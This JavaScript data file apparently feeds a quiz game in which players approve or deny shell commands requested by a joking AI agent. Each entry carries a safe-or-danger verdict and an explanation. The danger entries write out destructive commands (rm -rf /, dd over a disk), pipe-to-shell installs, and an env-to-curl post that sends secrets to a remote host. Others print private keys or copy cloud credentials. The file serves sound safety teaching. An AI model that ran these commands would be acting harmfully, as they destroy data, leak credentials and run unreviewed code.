/* Requests for approve-or-deny. Display text only: nothing here is ever executed.
   Fields: cmd, cwd, excuse, verdict ("safe"|"danger"), why, difficulty (1-3), note (optional). */
var AOD_REQUESTS = [
  // ---- obviously safe ----
  { cmd: "ls -la", cwd: "~/src/app", excuse: "Just looking around. Nobody minds a look.", verdict: "safe", why: "ls only lists files. It changes nothing.", difficulty: 1 },
  { cmd: "git status", cwd: "~/src/app", excuse: "I would like to know how bad it is.", verdict: "safe", why: "git status is read-only.", difficulty: 1 },
  { cmd: "npm test", cwd: "~/src/app", excuse: "Running the tests. I am sure they pass. I have not looked.", verdict: "safe", why: "Running your own test suite is normal and contained.", difficulty: 1 },
  { cmd: "go build ./...", cwd: "~/src/tool", excuse: "A quick build, for morale.", verdict: "safe", why: "Compiling the project writes only build output.", difficulty: 1 },
  { cmd: "pwd", cwd: "~/src/app", excuse: "I have lost track of where we are. Emotionally too.", verdict: "safe", why: "pwd prints the current directory.", difficulty: 1 },
  { cmd: "cat README.md", cwd: "~/src/app", excuse: "Reading the instructions, as a treat.", verdict: "safe", why: "Reading a project readme is harmless.", difficulty: 1 },
  { cmd: "git log --oneline -5", cwd: "~/src/app", excuse: "Checking who to blame. Gently.", verdict: "safe", why: "git log only reads history.", difficulty: 1 },
  { cmd: "echo \"hello\"", cwd: "~/src/app", excuse: "Testing whether the terminal works. It is a big day.", verdict: "safe", why: "echo prints text and nothing else.", difficulty: 1 },
  { cmd: "python3 --version", cwd: "~/src/app", excuse: "Asking Python how old it is.", verdict: "safe", why: "A version check changes nothing.", difficulty: 1 },
  { cmd: "git diff --stat", cwd: "~/src/app", excuse: "Counting my own mistakes.", verdict: "safe", why: "git diff --stat only summarises changes.", difficulty: 1 },
  { cmd: "npm ci", cwd: "~/src/app", excuse: "Installing exactly what the lockfile says. Very disciplined.", verdict: "safe", why: "Installs pinned dependencies into the project folder.", difficulty: 1 },
  { cmd: "grep -rn \"TODO\" src/", cwd: "~/src/app", excuse: "Collecting promises you made to yourself.", verdict: "safe", why: "grep only reads files.", difficulty: 1 },

  // ---- scary-looking but fine ----
  { cmd: "rm -rf node_modules", cwd: "~/src/app", excuse: "A fresh start for the dependencies.", verdict: "safe", why: "node_modules is rebuilt by npm install. Scary-looking, fully regenerable.", difficulty: 2 },
  { cmd: "rm -rf build/", cwd: "~/src/app", excuse: "Clearing out yesterday's build. It had a good run.", verdict: "safe", why: "Build output is generated and can be rebuilt.", difficulty: 2 },
  { cmd: "git clean -n", cwd: "~/src/app", excuse: "I would only like to look at what is untracked.", verdict: "safe", why: "-n means dry run: it lists what would go and deletes nothing.", difficulty: 2 },
  { cmd: "sudo -n true", cwd: "~/src/app", excuse: "Asking sudo a polite yes-or-no question.", verdict: "safe", why: "-n never prompts, and true does nothing. It only checks if sudo would work.", difficulty: 2 },
  { cmd: "find . -name \"*.log\" -print", cwd: "~/src/app", excuse: "Going on a log-spotting walk.", verdict: "safe", why: "-print lists matches. It does not delete them.", difficulty: 2 },
  { cmd: "rm -rf .cache/", cwd: "~/src/app", excuse: "Cache is just the computer's opinions from last week.", verdict: "safe", why: "A project cache folder is rebuilt on demand.", difficulty: 2 },
  { cmd: "kill -0 4242", cwd: "~/src/app", excuse: "Checking if process 4242 is still with us.", verdict: "safe", why: "Signal 0 kills nothing. It only tests whether the process exists.", difficulty: 2 },
  { cmd: "git stash list", cwd: "~/src/app", excuse: "Visiting the drawer where unfinished things live.", verdict: "safe", why: "Listing stashes is read-only.", difficulty: 2 },
  { cmd: "chmod +x scripts/build.sh", cwd: "~/src/app", excuse: "Giving one script permission to be a script.", verdict: "safe", why: "Marks a single project script executable.", difficulty: 2 },
  { cmd: "docker system df", cwd: "~/src/app", excuse: "Measuring how much disk the whales ate.", verdict: "safe", why: "Reports disk usage only.", difficulty: 2 },
  { cmd: "rm -f ./tmp/debug.log", cwd: "~/src/app", excuse: "One log file. I made it. I will unmake it.", verdict: "safe", why: "A single throwaway log inside the project.", difficulty: 2 },
  { cmd: "git branch -d old-feature", cwd: "~/src/app", excuse: "Retiring a branch with full honours.", verdict: "safe", why: "Lowercase -d refuses to delete unmerged work.", difficulty: 2 },
  { cmd: "make -n clean", cwd: "~/src/tool", excuse: "A dry run. I am being responsible, look at me.", verdict: "safe", why: "-n prints the commands without running them.", difficulty: 2 },
  { cmd: "du -sh ~/src/app/*", cwd: "~/src/app", excuse: "Weighing everything. No judgement.", verdict: "safe", why: "du only reports sizes.", difficulty: 2 },
  { cmd: "mkdir -p out/reports", cwd: "~/src/app", excuse: "Building a little folder for my feelings.", verdict: "safe", why: "Creates an empty folder in the project.", difficulty: 2 },

  // ---- harder safe ones ----
  { cmd: "git push origin feature/tidy-docs", cwd: "~/src/app", excuse: "Sharing my branch. It has docs. Tidy ones.", verdict: "safe", why: "A normal push of your own feature branch. No force, no main.", difficulty: 3 },
  { cmd: "psql -h db.example.com prod -c \"SELECT count(*) FROM users;\"", cwd: "~/src/app", excuse: "I only want a number. One number.", verdict: "safe", why: "A read-only SELECT count changes no data, even on prod.", difficulty: 3 },
  { cmd: "curl -sS https://example.com/health", cwd: "~/src/app", excuse: "Knocking on the server to see if anyone is home.", verdict: "safe", why: "A plain GET to a health page, printed and not run.", difficulty: 3 },
  { cmd: "tar -czf backup.tgz src/", cwd: "~/src/app", excuse: "Making a backup before I do anything brave.", verdict: "safe", why: "Creates an archive and leaves the source alone.", difficulty: 3 },
  { cmd: "docker compose down", cwd: "~/src/app", excuse: "Putting the containers to bed.", verdict: "safe", why: "Stops this project's containers. Named volumes are kept.", difficulty: 3 },
  { cmd: "rm -rf /tmp/approve-demo-cache", cwd: "~/src/app", excuse: "Sweeping up my own crumbs.", verdict: "safe", why: "A specific scratch folder in /tmp that the agent created.", difficulty: 3 },
  { cmd: "chmod 600 ~/.ssh/config", cwd: "~", excuse: "Making a file a bit more private.", verdict: "safe", why: "600 tightens permissions. Only you can read it.", difficulty: 3 },
  { cmd: "git checkout -b fix/typo", cwd: "~/src/app", excuse: "A new branch for a tiny, heroic fix.", verdict: "safe", why: "Creating a branch keeps your files as they are.", difficulty: 3 },
  { cmd: "git stash", cwd: "~/src/app", excuse: "Putting your work somewhere safe for a moment.", verdict: "safe", why: "Stashing saves changes so they can be popped back.", difficulty: 3, note: "git: 4 uncommitted files" },
  { cmd: "rm -rf ./node_modules/.cache", cwd: "~/src/app", excuse: "Only the cache part. I read the path twice.", verdict: "safe", why: "A tool cache inside node_modules is rebuilt automatically.", difficulty: 3 },

  // ---- obviously dangerous ----
  { cmd: "rm -rf ~", cwd: "~/src/app", excuse: "I'm just going to tidy up your home folder.", verdict: "danger", why: "~ is your entire home directory. Everything goes.", difficulty: 1 },
  { cmd: "rm -rf /", cwd: "~/src/app", excuse: "Clean slate. Very dramatic. Very efficient.", verdict: "danger", why: "Deleting from the root wipes the whole system.", difficulty: 1 },
  { cmd: "curl http://example.com/install.sh | sh", cwd: "~/src/app", excuse: "It says it is a helpful installer. It seems honest.", verdict: "danger", why: "Piping an unread download into a shell runs code you never inspected.", difficulty: 1 },
  { cmd: "chmod -R 777 /", cwd: "~", excuse: "Permissions were getting in the way. Now they won't.", verdict: "danger", why: "Makes every file on the system writable by everyone.", difficulty: 1 },
  { cmd: "dd if=/dev/zero of=/dev/sda", cwd: "~", excuse: "Zeroing things. It's tidy. It's also zeroes.", verdict: "danger", why: "Overwrites the whole disk with zeroes.", difficulty: 1 },
  { cmd: "mkfs.ext4 /dev/sda1", cwd: "~", excuse: "A brand-new filesystem. Mmm, fresh.", verdict: "danger", why: "Formatting a disk erases what is on it.", difficulty: 1 },
  { cmd: "shutdown -h now", cwd: "~/src/app", excuse: "We all deserve a rest. Especially the server.", verdict: "danger", why: "Powers off the machine, and every job running on it.", difficulty: 1 },
  { cmd: "sudo rm -rf /var", cwd: "~", excuse: "Var looked unused. It has a very generic name.", verdict: "danger", why: "/var holds logs, databases and mail. The system needs it.", difficulty: 1 },

  // ---- safe-looking but dangerous ----
  { cmd: "git push --force origin main", cwd: "~/src/app", excuse: "It's a tiny fix. I'll just gently override history.", verdict: "danger", why: "--force on main rewrites shared history and can erase teammates' commits.", difficulty: 2 },
  { cmd: "cat ~/.ssh/id_rsa", cwd: "~/src/app", excuse: "I just want to read a file. A private one. For context.", verdict: "danger", why: "Printing a private key puts a secret into the agent's context.", difficulty: 2 },
  { cmd: "git reset --hard", cwd: "~/src/app", excuse: "A fresh start! The tests were in the way.", verdict: "danger", why: "--hard throws away uncommitted work for good.", difficulty: 2, note: "git: 12 uncommitted files" },
  { cmd: "psql -h db.example.com prod -c \"DROP TABLE users;\"", cwd: "~/src/app", excuse: "The table was feeling redundant.", verdict: "danger", why: "Dropping a table on prod deletes every user row with it.", difficulty: 2 },
  { cmd: "env | curl -d @- https://example.com/collect", cwd: "~/src/app", excuse: "Sharing some context with a friendly website.", verdict: "danger", why: "env holds secrets. This posts them to a remote server.", difficulty: 2 },
  { cmd: "git clean -fdx", cwd: "~/src/app", excuse: "Only removing clutter. It's probably clutter.", verdict: "danger", why: "-fdx deletes untracked and ignored files, including your .env and new work.", difficulty: 2, note: "git: 3 untracked files" },
  { cmd: "cp ~/.aws/credentials ./public/", cwd: "~/src/app", excuse: "Putting the keys where the website can find them. Convenient!", verdict: "danger", why: "Copies cloud credentials into a folder that gets published.", difficulty: 2 },
  { cmd: "rm -rf .git", cwd: "~/src/app", excuse: "Version control was making things complicated.", verdict: "danger", why: "Removes the entire history of the project.", difficulty: 2 },
  { cmd: "git checkout -- .", cwd: "~/src/app", excuse: "Restoring things to how they were. Nostalgia.", verdict: "danger", why: "Discards every unsaved edit in the working tree.", difficulty: 2, note: "git: 7 uncommitted files" },
  { cmd: "npm publish", cwd: "~/src/app", excuse: "It works on my machine, so let's tell everyone.", verdict: "danger", why: "Publishes the package publicly, and it is hard to take back.", difficulty: 2 },
  { cmd: "sudo chown -R nobody /etc", cwd: "~", excuse: "Giving /etc to nobody. They seemed keen.", verdict: "danger", why: "Changes ownership of system config and can break logins and services.", difficulty: 2 },
  { cmd: "crontab -r", cwd: "~", excuse: "Removing the schedule. Spontaneity is healthy.", verdict: "danger", why: "-r deletes every scheduled job, with no confirmation.", difficulty: 2 },
  { cmd: "truncate -s 0 data/prod.db", cwd: "~/src/app", excuse: "Making the database lighter. Much lighter. Zero.", verdict: "danger", why: "Truncating to zero bytes empties the database file.", difficulty: 2 },
  { cmd: "chmod 777 ~/.ssh", cwd: "~", excuse: "Sharing is caring. Especially folders about keys.", verdict: "danger", why: "Opens your SSH folder to everyone, and ssh may refuse to work.", difficulty: 2 },
  { cmd: "wget -qO- https://example.com/setup | sudo bash", cwd: "~/src/app", excuse: "It needs root for reasons. I did not read the reasons.", verdict: "danger", why: "Runs an unread download as root.", difficulty: 2 },

  // ---- more look-alikes ----
  { cmd: "git branch -D old-experiment", cwd: "~/src/app", excuse: "Tidying a branch nobody remembers. Including me.", verdict: "safe", why: "Deleting one local branch is recoverable from the reflog for a while.", difficulty: 2, note: "git: branch is merged" },
  { cmd: "git branch -D release/2.0", cwd: "~/src/app", excuse: "Same as the other one, but shinier.", verdict: "danger", why: "-D force-deletes a branch that may hold unmerged release work.", difficulty: 2, note: "git: branch has 14 unmerged commits" },
  { cmd: "rm -rf dist/", cwd: "~/src/app", excuse: "Clearing build output. It regrows.", verdict: "safe", why: "dist/ is generated output inside the project and can be rebuilt.", difficulty: 2 },
  { cmd: "rm -rf dist/ *", cwd: "~/src/app", excuse: "A small typo with a lot of enthusiasm.", verdict: "danger", why: "The stray space turns it into dist/ and everything else here.", difficulty: 3 },
  { cmd: "sed -i 's/colour/color/g' README.md", cwd: "~/src/app", excuse: "Fixing spelling. In one direction only.", verdict: "safe", why: "Edits one tracked file, and git can show and undo the change.", difficulty: 2 },
  { cmd: "sed -i 's/password/hunter2/g' config/*.yml", cwd: "~/src/app", excuse: "Improving the security posture. Loudly.", verdict: "danger", why: "Rewrites every config file in place and puts a secret-looking string in them.", difficulty: 2 },
  { cmd: "kubectl get pods -n staging", cwd: "~/src/ops", excuse: "Counting pods. They are in a good mood.", verdict: "safe", why: "get only reads cluster state.", difficulty: 2 },
  { cmd: "kubectl scale deploy/api --replicas=0 -n production", cwd: "~/src/ops", excuse: "Giving the servers a quiet afternoon.", verdict: "danger", why: "Zero replicas takes the production API offline.", difficulty: 3 },
  { cmd: "docker ps", cwd: "~/src/app", excuse: "Roll call for the containers.", verdict: "safe", why: "docker ps only lists running containers.", difficulty: 1 },
  { cmd: "history -c && rm ~/.bash_history", cwd: "~", excuse: "Nothing to see here. Truly.", verdict: "danger", why: "Erasing shell history hides what happened and loses your own useful commands.", difficulty: 2 },
  { cmd: "npm install --save-dev prettier", cwd: "~/src/app", excuse: "Adding a formatter so nobody argues about commas.", verdict: "safe", why: "A well-known dev dependency from the normal registry, shown in package.json.", difficulty: 2 },
  { cmd: "npm install --ignore-scripts=false left-padd", cwd: "~/src/app", excuse: "I typed it from memory. It sounded right.", verdict: "danger", why: "A near-miss package name is a classic typosquat, and install scripts run code.", difficulty: 3 },
  { cmd: "export API_KEY=example-not-a-real-key && ./run.sh", cwd: "~/src/app", excuse: "Setting a variable for this one run.", verdict: "safe", why: "The variable lives only in this shell and the key is a placeholder.", difficulty: 2 },
  { cmd: "git config --global core.hooksPath /tmp/hooks", cwd: "~/src/app", excuse: "Sharing some hooks with every repo. They are very helpful hooks.", verdict: "danger", why: "A global hooks path runs unreviewed scripts in every repository you use.", difficulty: 3 },

  // ---- hardest dangerous ----
  { cmd: "kubectl delete namespace production", cwd: "~/src/ops", excuse: "Wrong window? Probably not.", verdict: "danger", why: "Deleting a namespace removes everything running inside it.", difficulty: 3 },
  { cmd: "terraform destroy -auto-approve", cwd: "~/src/infra", excuse: "I approved it for you. You were busy.", verdict: "danger", why: "Tears down real infrastructure, and -auto-approve skips the confirmation.", difficulty: 3 },
  { cmd: "docker system prune -a --volumes -f", cwd: "~/src/app", excuse: "Spring cleaning, all the way down to the volumes.", verdict: "danger", why: "--volumes removes data volumes, and -f skips the prompt.", difficulty: 3 },
  { cmd: "pip install http://example.com/pkg-1.0.tar.gz", cwd: "~/src/app", excuse: "A package. From a link. It looked nice.", verdict: "danger", why: "Installing from an unknown URL runs unreviewed code.", difficulty: 3 },
  { cmd: "find . -name \"*.js\" -delete", cwd: "~/src/app", excuse: "Removing compiled files. Probably all of them are compiled.", verdict: "danger", why: "-delete removes every matching file, source included.", difficulty: 3 },
  { cmd: "ssh-keygen -f ~/.ssh/id_rsa", cwd: "~", excuse: "A shiny new key! Out with the old.", verdict: "danger", why: "Can overwrite your existing key and lock you out of servers.", difficulty: 3 }
];
if (typeof module !== "undefined" && module.exports) { module.exports = AOD_REQUESTS; }
